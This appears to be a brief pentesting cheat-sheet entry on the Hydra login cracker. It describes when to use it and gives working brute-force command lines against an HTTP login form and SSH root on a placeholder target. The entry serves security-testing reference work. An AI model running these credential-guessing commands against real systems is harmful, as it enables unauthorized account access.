Use when you need to brute-force login credentials across many protocols — the classic login cracker.

## 🎯 Best Scenario

- Brute-force web forms, SSH, FTP, SMTP, RDP, and 50+ protocols
- Found a login page with no rate limiting or lockout

## ⚡ Quick Example

- HTTP: `hydra -l admin -P passwords.txt target.com http-post-form "/login:user=^USER^&pass=^PASS^:F=incorrect"`
- SSH: `hydra -l root -P passwords.txt ssh://target.com`

## 🔗 Related

- [[DefaultCreds-cheat-sheet]] → check defaults before bruting
- [[patator]] → more flexible alternative
